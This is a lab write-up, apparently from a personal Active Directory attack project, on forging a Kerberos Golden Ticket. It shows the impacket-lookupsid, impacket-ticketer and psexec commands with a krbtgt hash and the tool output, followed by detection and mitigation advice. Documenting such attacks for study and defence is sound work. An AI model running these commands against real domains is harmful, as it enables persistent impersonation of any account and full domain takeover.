# 07 - Golden Ticket

## What It Exploits
Every Kerberos ticket in an Active Directory domain is trusted because it is cryptographically signed using the `krbtgt` account's password hash. If an attacker obtains that hash (as done in this lab via DCSync), they can forge a completely valid-looking Kerberos Ticket Granting Ticket (TGT) for any user — including users that don't exist in AD at all — claiming any group membership, including Domain Admins. This is called a "Golden Ticket" because it functions as a master key: it bypasses the domain controller's normal authentication process entirely and remains valid until the `krbtgt` password is rotated.

## Prerequisites
- The `krbtgt` account's NTLM hash (obtained via DCSync — see `06-dcsync.md`)
- The domain's SID
- The domain name

## Attack Steps

Retrieve the domain SID:
```bash
impacket-lookupsid corp.local/Administrator:'admin@123'@192.168.56.10 -head -5
```
Result: `Domain SID is: S-1-5-21-224622595-1372249752-3121549407`

Forge a Golden Ticket for a nonexistent user (`hacker`), signed with the stolen `krbtgt` hash, claiming Domain Admin group membership:
```bash
impacket-ticketer -nthash 318185aeaefa3d221cede9d41481436b -domain-sid S-1-5-21-224622595-1372249752-3121549407 -domain corp.local hacker
```

Output confirms the ticket was built and signed entirely offline, with no interaction with the DC's authentication service:

[] Creating basic skeleton ticket and PAC Infos
[] Customizing ticket for corp.local/hacker
[] PAC_LOGON_INFO
[] PAC_CLIENT_INFO_TYPE
[] EncTicketPart
[] EncAsRepPart
[] Signing/Encrypting final ticket
[] PAC_SERVER_CHECKSUM
[] PAC_PRIVSVR_CHECKSUM
[] EncTicketPart
[] EncASRepPart
[] Saving ticket in hacker.ccache


The forged ticket is now saved locally as `hacker.ccache`, ready to be used with any Kerberos-authenticated tool against the domain (e.g., `psexec`, `wmiexec`) to authenticate as a fabricated Domain Admin — without ever touching the DC's logon process.

## Screenshots
![Golden Ticket successfully forged offline with impacket-ticketer](../../screenshots/SC_18-creating_the_forged_ticket.png)

## Impact
Possessing the `krbtgt` hash grants an attacker a persistent, offline method to impersonate any identity in the domain — including nonexistent, fully privileged accounts — indefinitely, until `krbtgt`'s password is rotated. This represents the most complete level of domain compromise achievable: authentication itself can no longer be trusted, since forged tickets are cryptographically indistinguishable from legitimate ones without specific detection tooling.

## Detection
- Golden Tickets are inherently difficult to detect via standard authentication logs, since they don't touch the DC's normal logon path in the way a real user does. Detection instead focuses on anomalies in ticket properties: unusually long ticket lifetimes, tickets for users that don't exist in AD, or PAC (Privilege Attribute Certificate) validation failures.
- **Event ID 4768/4769** correlated against known valid accounts — a ticket referencing a SID or username with no corresponding AD object is a strong indicator.
- Dedicated AD threat-detection tooling (e.g., Microsoft Defender for Identity) specifically flags forged/anomalous Kerberos tickets that standard Windows auditing alone will miss.

## Mitigation
- Rotate the `krbtgt` password **twice** (per Microsoft's guidance, due to password history) immediately after any suspected domain compromise — this invalidates all previously forged Golden Tickets.
- Limit and monitor which accounts can perform DCSync-equivalent replication, since that's the prerequisite step that makes this attack possible at all.
- Deploy dedicated AD threat-detection tooling capable of identifying anomalous or forged Kerberos ticket properties, since traditional event log monitoring alone is insufficient here.

## Lab Notes (troubleshooting)
Using the forged ticket to authenticate (`impacket-psexec -k -no-pass corp.local/hacker@dc01.corp.local`) required Kerberos-compatible hostname resolution, which failed initially since Kali had no way to resolve `dc01.corp.local`. This was addressed by adding a static hosts entry (`192.168.56.10 dc01.corp.local`) pointing Kali at the DC directly.

A recurring clock-skew issue (`KRB_AP_ERR_SKEW`) also resurfaced at this stage, consistent with earlier attacks in this lab — a reminder that Kerberos-based attacks are highly time-sensitive, and any VM restart in an isolated lab environment can silently desync clocks again even after a prior fix. The Golden Ticket itself was successfully forged and verified via `ticketer`'s output regardless of this final login step, since ticket forging is a fully offline cryptographic operation independent of live DC time sync.
